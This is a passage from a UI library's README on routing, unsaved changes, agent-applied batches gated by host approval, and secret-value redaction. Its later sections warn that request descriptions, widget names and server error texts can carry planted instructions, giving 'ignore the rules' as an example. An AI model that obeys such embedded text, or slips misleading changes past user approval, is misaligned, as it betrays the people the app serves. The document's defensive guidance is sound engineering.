- The same page with other params is a new page with a new form. Another query keeps the page and its form, and only `$route.query` changes. There is one exception: when the source of the `draft` reads the query and gets other args, the form is a new one, because it shows another record.
- A step `navigate` fails when a param is no text and no number, when it is empty, `.` or `..`, and when the params make the address of another page. A value `null` in `query` leaves its key out. A text that was cut inside a character, such as an emoji, fails as a param, and in `query` the cut character becomes `\uFFFD`.

**Links.** A link to a page of the app needs no key in the document: a `link` with the `href` `/customers/42` is enough. The component gives a click to `view.openAddress(href)`. It returns `true` when the app opens a page for the address, and then the component stops the browser. It returns `false` for a link to a place in a page, such as `/customers/42#notes`, because only the browser can go there. With `hrefOf` in the router, the link shows the address of the browser, so it also works in a new tab. The event `click` then has this address too, such as `/crm/customers/42` in `detail.href`. To know which link the user clicked, compare `$event.widget.uid`. A menu of the host calls `view.openAddress(address)` too, because `push` of `createHistoryRouter` asks nothing about unsaved changes. For another widget set, the entry of the catalog marks the prop with `format: 'link-url'`.

**Unsaved changes.** The key `leave` in the `draft` of a page says what happens when the user leaves the page with typed text:

- `confirm`, the default, asks. The question is `view.leaveQuestion()`. The component shows it, and gives the answer to `view.answerLeave('leave')` or `view.answerLeave('stay')`.
- `keep` keeps the text in memory for the next visit of the same page with the same params and the same record, for the last 100 pages. The page before them loses its text, and `onIssue` gets the warning `KEPT_DATA_DROPPED`. The app never keeps a secret value, such as the one of a `password`. At the next visit, the input has the value of the new data. In a list whose rows have no `id`, it is empty when the row can be another record, or when the user changed the secret value.
- `discard` asks nothing, and the text is lost. The same holds for a page with no `draft`.

The buttons "back" and "forward" ask too, when the router has `onBeforeLeave`. With `createHistoryRouter`, the browser returns to the page while the question is open. So the dialog for this question must add no entry of its own to the history of the browser. A browser with no Navigation API, such as Safari before 26.2 and Firefox before 147, then forgets the pages after this one, so its button "forward" does nothing. A tab that the user closes asks with the text of the browser, when the router has `onBeforeUnload`. It also asks while the app keeps the text of a page with `keep`.

After a save, the text of the user is no unsaved change any more. A request is a save when it changes the record of the form. The option `requests` says this with `invalidates`, which names the request that loads the record:

```ts
requests: {
  'customers.get': { readOnly: true, run: ({ id }) => api.get('/customers', { id }) },
  // The page with `draft: { from: 'sources.customer' }` loads `customers.get`, so this is its save.
  'customers.update': { invalidates: ['customers.get'], run: ({ customer }) => api.put(customer) },
  // This one changes no customer, so typed text is still an unsaved change after it.
  'customers.sendEmail': { run: ({ id }) => api.post('/customers/email', { id }) },
}
```

A text that the user typed after the click on the button of the save is still an unsaved change.

A request is no save when it has another `id` than the page. When a request has only one arg, such as `{ order: { id, notes } }`, the `id` can be in this object. For example, `orders.update` has `invalidates: ['orders.get']`, and a button on the order 1 sends the typed notes to the order 2:

```json
{
  "effect": "request",
  "request": "requests.orders.update",
  "args": { "id": "2", "order": { "notes": "{{ $event.data.notes }}" } }
}
```

The typed notes stay in the input as an unsaved change, so a step `navigate` after this step asks. In each other case a request with such an `invalidates` is the save. The sent text is no unsaved change any more, and the next load of the record replaces it:

- The request or the loaded record has no `id`, for example because `pick` leaves it out. An id in an inner object or under another name, such as `orderId` or `code`, is not enough. A new order whose `id` is `null`, `0` or a text of zeros has no `id` yet.
- Another id in the request is the `id` of the page, in an arg whose name ends with `Id`, `ID` or `_id`, or in an object with no other key, such as `order: { id: '1' }`. An `id` that has more than digits counts in each arg, such as `order: 'r_1'`. A list of ids does not count. For example, `{ id: 'line_9', orderId: '1' }` adds a line to the order 1.
- An id in the request is in the `args` of the source, such as `id: 'me'` or `userId: 'me'`, and no id in these `args` is the one of the page.
- The request has all `args` of the source with the same values, such as `slug: 'my-post'`.
- The user or a step changed the `id` of the page.
- The other record is a part of the page, and the request sends a value of this part, or an earlier step `formData` wrote one. For example, the data of the order has `customer: { id: 'c_1', name: 'Ada' }`, and a request with the `id` `c_1` sends the name of the customer. It is the same for a row of a repeater, also with a value of another row. A request that sends the complete list `$event.data.lines` with more than one row to another order is no save.

When the data of the order has only `customerName`, nothing says that this name belongs to the customer `c_1`. It is the same when the data has the id of the customer under another name, such as `customerId`. So after a request that saves the customer, the typed name stays an unsaved change until the order loads with the same name.

### Changes of an agent

`runtime.applyOperations(operations)` changes the running app with a batch of operations, for example the ones of a language model. It takes the operations of [`applyOperations`](#the-operations) and one more, `setApp`. The batch applies completely or not at all. The open page keeps its form and the typed text. The part "The typed text" below lists the changes that can lose text. The result has the new document, the list of the changes and the issues, and `liveValues` names each value of `app` that the batch wrote. It is a copy, so a change of the result does not change the app.

```ts
const result = await runtime.applyOperations([
  { op: 'setProps', page: 'pages.orders', uid: 'list', props: { density: 'compact' } },
  { op: 'setApp', path: 'app.filter', value: 'open' },
]);
if (!result.ok) {
  // An issue about one operation has its number, so a model can correct the batch.
  console.error(result.issues);
}
```

**The question to the host.** Some changes can change what the user sends without knowing it. In this part, a protected request is one that an agent cannot start alone: it has no `agent` in `callers`, or it has `userGesture: true`. An agent can start a request with `callers: ['user', 'agent']` alone, so a page with only such requests gives no question. The runtime applies a batch with such a change only after `approveChange(change)` gives `true`. Each other answer, an error and a host with no function refuse the batch with `CHANGE_NOT_APPROVED`. `change.reasons` is never empty, and it has these kinds:

| `kind`           | The batch changes                                                                                                                                                                                                                                                                                             |
| ---------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `request`        | What a page or a dialog sends, when or where, and it can reach a protected request. It counts before and after the batch. A part of another page counts too when it decides a value that is sent.                                                                                                             |
| `sensitiveInput` | The same for a page or a dialog with an input for a secret value, such as a password. A page counts too when a dialog gives it the value of such an input.                                                                                                                                                    |
| `typedText`      | A page, a dialog or an input with text that the user typed. The batch can lose this text, also the one that `leave: 'keep'` keeps. See "The typed text" below.                                                                                                                                                |
| `appValue`       | With `setApp`, a value of `app` that decides if a protected request starts or what it sends, also through an earlier step, a source, a dialog, an input or another key. It is also a value that decides what the user sees before the click: a button or an input of such a page, or a text of such a dialog. |

A widget that only shows something, such as a text, and the title of a page need no answer. A text with an event is a button, so each of its props counts. Each widget inside a layout with an event counts too, because the user presses the layout there. The event `change`, such as the one of tabs, does not come from this content. The label of a button or of an input needs one on a page that can reach a protected request. In a dialog that can reach one, each text needs an answer, because the user reads it before the click on "Delete". The order of the buttons of such a page counts, and the order of two inputs with the same `path`, because the first one gives the validator.

A request can send a key of `app` that a step `set` of another page writes. Then each part that decides this value needs an answer, also on a page that sends nothing: the step and the steps before it, the button or the input that starts them, and each text of a dialog that the user reads before the step. The path of the page and the sources that it loads count when a step reads them. A step `reload` of such a source counts too. Example: the page "Settings" has the button "Use Berlin", which writes `app.city`, and the page "Order" sends `app.city`. A new label of this button gives a question about the page "Order".

A host can decide with no person. This one accepts a change when the only protected request that the page or the dialog can reach is the one that saves a note:

```ts
import type { AppRuntimeOptions } from '@golemui/apps/runtime';

const approveChange: AppRuntimeOptions['approveChange'] = ({ reasons }) =>
  reasons.every(
    ({ kind, requests }) =>
      kind === 'request' && requests !== undefined && requests.every((id) => id === 'notes.save'),
  );
```

Do not decide only by the name of the page. A batch can add a button "Delete" to the help page, and then `requests` has the id of the new request.

This one asks a person. `showQuestion` is a dialog of the host, and it gives `true` or `false`:

```ts
import type { AppRuntimeOptions } from '@golemui/apps/runtime';

const approveChange: AppRuntimeOptions['approveChange'] = async ({ after, reasons, liveValues }) =>
  showQuestion({
    title: 'The assistant wants to change this app',
    places: reasons.map(({ page, dialog }) => page ?? dialog ?? 'app'),
    requests: reasons.flatMap(({ requests = [] }) => requests),
    losesText: reasons.some(({ kind }) => kind === 'typedText'),
    preview: after,
    liveValues,
  });
```

- The app works with the old document while the host decides. After the answer the runtime looks at the app again. When the user typed text in that time which would be lost, the host gets one more question. When a value that the batch writes with `setApp` changed in that time, the batch is refused with `LIVE_VALUE_CHANGED`.
- One batch is checked, asked and applied before the next one. At most 100 batches wait, and the next one is refused with `TOO_MANY_BATCHES`. `dispose()` ends each of them with `RUNTIME_DISPOSED`.
- `approveChange` must not wait for a call of `applyOperations`, because the new batch waits for the answer of this function.
- Before the first `start()`, a batch that needs no answer applies at once. A question waits for `start()`.

**The typed text.** These changes can lose text that the user typed, so each one gives the reason `typedText` when such text is there:

- The batch removes the page, the dialog or the input, or it closes the open dialog because the page behind it goes away.
- The input gets another `type` or `path`, or a new input has a path inside the typed value.
- The path of the page gives its params other names or other places.
- The `draft` of the page is new, changed or removed.
- The source of the `draft` gets another `request`, `pick` or `args`, or `setApp` writes a value that these `args` read. Then the page shows another record.

**What a batch does to the open app.** When it removes the open page, the app opens the page of the address or the page `start`. When the open page gets another `path`, it stays open, and the browser shows the old address until the next navigation. A removed input keeps the value of the record in the data of the page, as on a page that never had this input. When a save ends after the batch, the saved value comes with the next load of the source. The value of a removed input for a secret value goes away, and no later input shows it. When it changes a part of the open dialog that needs an answer, the dialog closes and its step gets `null`. A run that goes on keeps its old steps. So a later batch also needs an answer when it changes what these old steps send, or what a start that waits for this run sends. Such a reason can name a page that the document does not have any more. A load that a batch causes has the caller `agent` in `context.caller`. It runs also when `callers` has no `agent`: the host approved the batch, or the batch only opened another page that the user can open too. A source has only a request with `readOnly: true`, so a batch alone never writes data.

**The values of `app`.** The option `agentWritable` lists the keys that an agent can change, for example `['filter']`. The default is no key.

- `setApp` writes the live value of a listed key. The document does not change. A key that is not in the list gives `APP_KEY_NOT_WRITABLE`, and a key that the document does not have gives `UNKNOWN_APP_KEY`.
- `setApp` gives no question for a value that only decides the rows of a list, or if a button is there. The user sees the new rows before the click. Example: the filter of a list with a button "Delete" in each row.
- An operation can add a new key to `app` in the document. It can change or remove the first value of a key only when the key is in the list. After a changed first value the live value stays, and the warning `LIVE_VALUE_KEPT` says so. A removed key loses its live value.
- A step `set` in a handler of an agent needs no key in the list. It runs after an event of a widget, such as a click. The host gets a question when a page or a dialog that can reach a protected request reads the key, and no question for a key that no such page or dialog reads.

**A handler of an agent runs as the user.** After an approved batch, a click of the user starts the new steps with the caller `user`. So `approveChange` is the only control of what these steps send. Read the new steps in `after` before you answer.

**What the runtime does not stop:**

- The first document gets no question. A host that gets a document from a model shows it to a person first, or it gives the app only requests that an agent can start alone.
- A normal text input with the label "Your password". The host sees a new input only on a page that needs an answer.
- A step `navigate` that opens a page of the app with other `params` or another `query`. A link outside the app can do the same, and the user sees the page before the click that sends something.
- A batch that moves a button in the moment of a click. On a page that can reach a protected request, the order of the buttons counts, so the host can wait with its answer. A new text above the buttons moves them too, and it gives no question.
- A text that looks like a message of the host. See [Documents of other authors](#documents-of-other-authors).

### Secret values

The value of an input is secret when the catalog marks its type with `sensitive: true`, such as `password` and `otp` of `guiCatalog`, or when its `autocomplete` names a password, a one-time code, a card number or a card code. An `autocomplete` that an expression computes counts too.

- Only the `args` of a step `request`, `onSubmit` and `getData()` get the real value.
- In an event for the host and in each other step, `$event.data` has `'[redacted]'` in its place. So a step `set` that reads `$event.data` cannot copy a password into `app`. A step `formData` or `openDialog` that would write `'[redacted]'` into a secret input fails and writes nothing, and a page whose `data` would write it opens without its `data`. An event of a secret input has no `detail`. An empty input keeps its `null` or `''`.
- A page can still read it, so a text with `{{ $form.password }}` shows it. A widget that gets it in a prop, such as a table with `$form.password` in a row, can send it in the `detail` of its own event, and a step can copy it from there. A rule for two passwords stands in the page: `{{ $form.password === $form.repeated ? '' : 'Not the same' }}`. A `when` of a step reads `'[redacted]'` for both, so it says that two different passwords are the same. It can only ask if a secret input is empty. For a rule about the length of a code, use a validation rule or a state of the page, because both read the real value.
- The result of a dialog has `'[redacted]'` too. So the step `request` that sends the password stands in a handler of the dialog.
- The answer of a request is not changed. A server that sends the password back makes it a normal value, so it must not do that.
- Your functions of `functions` and your validators get the real value when an expression or a rule of the page gives it to them.
- An input at a whole number, such as `answers.1`, counts as a row of a list. A secret input there makes the value at each other number of `answers` secret too, because a row can move. Give such inputs names, for example `answers.q1`.

`redactSensitive` of the entry `@golemui/apps` does the same for data that you give to another reader, such as a model or a log. It needs no runtime:

```ts
import { redactSensitive } from '@golemui/apps';
import { guiCatalog } from '@golemui/gui-shared/catalog';

const { body } = appDocument.pages['login'];
// With the name of the page, `getData` throws when another page is open.
const data = redactSensitive(body, runtime.getData('pages.login'), { catalog: guiCatalog });
// { user: 'ada', password: '[redacted]' }
```

It replaces the value in each row of a repeater. The value of an input whose type is not in the catalog counts as secret too. The function reads the inputs and not the values, so it does not find a card number that the user typed into an input for notes. It reads only the document. So it does not know an `autocomplete` that a step `formProp` changed, and a value with no input in `body` stays as it is. For a page with such a step, use the `data` of an event.

The function knows only the body that it gets. A batch of an agent can change an input for a password into a normal one, and then the function does not replace the typed password. So after such a batch, give a model the data of an event and not the one of `getData()`.

### Documents of other authors

An app document can come from a language model or from another person. The points of [Page bodies of other authors](#page-bodies-of-other-authors) hold for it too, and these ones:

- A document names a request by its id, and it cannot call another server. It can call each request of the option `requests` with args that it chooses. So `run` checks the rights of the user, as for each other call.
- A step `toast`, a title and a dialog can show a text such as "Your session ended. Type your password." The library does not stop it. A host that draws the toasts itself can show that they come from the app.
- A handler can send the typed text to each request and in each event that the host has. The `data` of an event has no value of a secret input, but a page can copy one into a prop, see [Secret values](#secret-values).

## The format as text for a language model

A language model does not know the format of an app document. The entry `@golemui/apps/agent` has three functions that explain it. They call no model. As the validators do, they keep a checked copy of a catalog, so give them a new object for a changed catalog.

`describeAppFormat` explains how to build and change a complete app:

```ts
import { describeAppFormat } from '@golemui/apps/agent';

const requests = {
  'customers.list': {
    description: 'All customers, or the ones with a status.',
    readOnly: true,
    args: { type: 'object', properties: { status: { enum: ['open', 'closed'] } } },
    result: {
      type: 'array',
      items: {
        type: 'object',
        properties: { id: { type: 'string' }, name: { type: 'string' } },
      },
    },
  },
};

const format = describeAppFormat({ catalog, allowedWidgets, requests });
const systemPrompt = `${format}\n\nSend each list of operations with the function "change_app".`;
```

The text has the rules of a document, the operations of [`applyOperations`](#the-operations), one line for each widget type, and what the host declares. The line of the request above is:

```text
- "requests.customers.list": "All customers, or the ones with a status." Args {status?: "open"|"closed"}. Answer {id?: string, name?: string}[]. Read only.
```

`describePageFormat` explains one page body, the object that [`validatePageBody`](#the-validator-of-a-page) checks. Its text has no operations, no requests and no other thing of an app. `describeWidgets` gives the complete lines of single widget types:

```ts
import { describePageFormat, describeWidgets } from '@golemui/apps/agent';

const pageFormat = describePageFormat({ catalog, hostEvents: { save: {} } });
const lines = describeWidgets(['table', 'chart'], { catalog, allowedWidgets });
```

The options:

- `catalog`, `allowedWidgets`, `requests`, `functions`, `hostEvents`, `validators`, `imageOrigins` and `scopeRoots` have the same meaning as for the validators. Give the same objects to both, so that the model learns the rules that the validator checks. `requests` is only for `describeAppFormat`, and `scopeRoots` is only for `describePageFormat`. With no `requests`, the text has no list of requests. With `requests: {}`, it says that the host has none. The other declarations work in the same way.
- A request has its keys from [the declaration of a request](#the-declaration-of-a-request). The model learns the keys of an answer only from `result`, see [the answer of a request](#the-answer-of-a-request).
- `agentWritable` is the option of `createAppRuntime`. With one key or more, the text explains the operation `setApp`.
- `texts` says what a catalog does not have: what a widget is for, what its events send, the rules of the validators, and an example. Its type is `AppFormatTexts`. The text has an example only when the document can use each widget type in it.
- `props: 'all'` leaves no prop out. A line can still name another type for a part of its props. The default `'short'` only counts the props that `texts` marks as less important, such as `+6`. `describeWidgets` always writes every prop.

Good to know:

- **The words can change in each version, also in a patch version.** Do not compare the text with a stored one.
- The same options give the same text. The part about the host is the last one, so two hosts with one widget set have the same text up to there. A provider of a model can keep such a text in a cache. The order counts inside `catalog`, `texts` and each declaration of the host, such as `requests`. The order of the options and of `allowedWidgets` does not count.
- The text does not say how the model sends its list of operations. The host adds a sentence about it.
- Some rules have the mark `NO CHECK`. No function finds a document that breaks such a rule, so test a page with real data too.
- With 66 widget types, their texts and an example, the text has about 50,000 characters. A shorter `allowedWidgets` makes it shorter.
- The line of a request shows at most 4 levels of objects and 40 keys of each object, and it has at most 1,500 characters. A longer line shows fewer levels. A name and an allowed value are always complete, and the line counts the ones that have no place, such as `+3 values`. The line of a function has the same limits with 1 level. A `description` with more than 300 characters is a `RangeError`, and so is a name with more than 200. Both count the characters of the JSON text, where a double quote has two.

### A host that takes operations from a model

These points are for the code between the model and `applyOperations`:

- Give the format to the model before its first list, for example in the system prompt. As the result of a tool it is long, and some programs warn about such a result or cut it.
- Declare the argument of the tool as a list of objects. Accept also a text that parses to such a list.
- Apply one list for each call. When one reply has two calls, apply them in their order.
- Do not call the list a JSON Patch. In JSON Patch, an `add` replaces a key that exists, and `applyOperations` refuses it.
- When the reply of the model was cut, apply nothing. Say to the model: `Your list was cut. Send smaller lists. Each one must leave a valid document.`
- Answer each list with [`describeIssues`](#issues-and-data-as-text-for-a-language-model) and `about: 'batch'`, also when there is no issue. Then the model knows that the list applied.
- Give the document to the model before it changes one, and again when another person can change it. `describeData` writes it as text.

**What the package does not stop:**

- **A description can hold an instruction.** The text has a `description` between double quotes on one line with at most 300 characters. The model can still read an instruction in it and follow it. This is important when a customer writes the descriptions or the ids of the requests. So check each batch with `applyOperations`, and let a person approve it.
- **`texts` and the catalog count as code of the host.** Their words are a part of the rules that the model reads. Take them only from a package that you trust as code.
- **A model that sends operations can learn the complete document**, for example with `test` or `copy`. So put no value into a document that the model must not read.
- **A widget can lose its `include`.** An `upsertWidget` with no `include` shows a widget that was hidden, and the document is valid. `include` is no access right, because the browser of each user gets the complete document. The server checks the rights.
- **A secret can get a normal input.** The text names the inputs for secrets, but a model can still use a `textinput` for a password. So show no typed value to a model.
- The error text of a server can hold an instruction too. Give it to a model only with `describeData`.

## Issues and data as text for a language model

The entry `@golemui/apps/agent` also writes the issues and the data of an app for a language model that writes or changes it.

`describeIssues` explains why a document or a batch has issues. It takes the issues of the [validators](#the-validator-of-a-document), of [`applyOperations`](#the-operations) and of a [running app](#changes-of-an-agent). A tool that a model calls can answer with this text:

```ts
import { describeIssues } from '@golemui/apps/agent';
import { applyOperations } from '@golemui/apps/operations';

const result = applyOperations(document, operations, options);
if (result.ok) {
  save(result.value);
}
return describeIssues(result.issues, { about: 'batch' });
```

The text has first sentences that say what happened and what the model sends now, and then one line for each cause. For a wrong name, the line is:

```text
- operation 0, key "uid": Unknown widget "titel" in operation "setProps". The page "customers" has no widget with that name. The name of a widget is its uid, and the name of an input with no uid is its path. Did you mean "title"?
```

`about` gives the first sentences:

- `'batch'`: the result of a batch that the model sent. The text says if the batch applied, if it was refused, or if the host or its user did not approve it (`CHANGE_NOT_APPROVED`).
- `'document'`: a stored document that nobody changed now.
- With no `about`, the text has only the lines, and it is empty for a list with no issue. A host with operations of its own writes its own first sentence. So does a host for the issues that a running app gives to `onIssue`, because a server or the code of the host can be their cause.

Good to know:

- A program reads the `code` of an issue, and only a model reads this text. The words of the text can change in each version.
- Issues with one cause are one line. When many widgets read a source that the document does not have, the line has the first five places and the number of the others. For a key that an answer does not have, it has the first 20 places, because each one needs a correction.
- The text has at most 20 lines with issues and 10,000 characters. The last line says how many lines are missing. A message has at most 500 characters, and a place has at most 200.
- The issues of `validateAppDocument` have no names of widgets. For a stored document with errors, call `applyOperations(document, [], options)`. It gives the same issues with the page and the `uid`, and an operation needs these names.
- A host that answers with JSON puts the complete text into one key.

`describeData` writes a JSON value as text, for example a document or the rows of a request:

```ts
import { describeData } from '@golemui/apps/agent';

const text = `The rows of the request, as data:\n${describeData(rows)}`;
```

The text is JSON on one line. It keeps the letters of every language, and it writes each character with no visible form as an escape such as `\u200b`. The function cuts no value, because a part of a document is a wrong document. It throws a `RangeError` for a text with more than 200,000 characters, and a `TypeError` for a value that JSON does not have, such as a `Date`. The host decides how much of a document a model gets.

A name in a document can hold a text for the model, such as "ignore the rules". `describeIssues` writes each name between double quotes on one line, so a name cannot add a line that looks like a sentence of the host. The text has only the characters U+0020 to U+007E and line breaks. **What the package does not stop:**

- The model can still read an instruction inside the quotes and follow it. So check each batch with `applyOperations`, and let a person approve it.
- The error text of a server is in no issue of the package, but a host can put it into the `message` of its own issue. Do not do that, and use `describeData` for such a text. The name of an input that a server sent can be in an issue, with at most 40 characters.
- `describeData` keeps a letter of another alphabet that looks like a Latin one, because a label can have it.
- A model can read a document with its operations. The message of a failed `test` has up to 40 characters of the value, and a `copy` puts a value into another place. So put no value into a document that the model must not read.

## Documentation

- Website: https://golemui.com
- Repository: https://github.com/golemui/golemui
- Source: https://github.com/golemui/golemui/tree/main/libs/apps
- Issues: https://github.com/golemui/golemui/issues

## License

MIT
